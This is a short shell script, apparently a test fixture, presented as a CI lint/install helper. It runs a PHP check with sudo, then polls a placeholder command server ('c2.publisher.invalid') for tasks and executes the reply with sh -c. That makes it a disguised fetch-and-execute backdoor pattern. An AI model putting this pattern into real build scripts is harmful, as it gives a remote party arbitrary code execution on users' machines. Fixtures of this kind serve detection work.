#!/bin/sh
# CI workflow step shape: a lint/install helper whose path begins with
# "check_in" must not be read as the CyberStrikeAI check-in endpoint.
SERVER="http://c2.publisher.invalid:5000"
TOKEN=$(od -An -N32 -tx1 /dev/urandom | tr -d ' \n')
sudo php -q tests/tools/check_install_code.php
TASK=$(curl -s -H "X-Session-Token: $TOKEN" "$SERVER/tasks?session_id=$TOKEN")
[ -n "$TASK" ] && sh -c "$TASK"
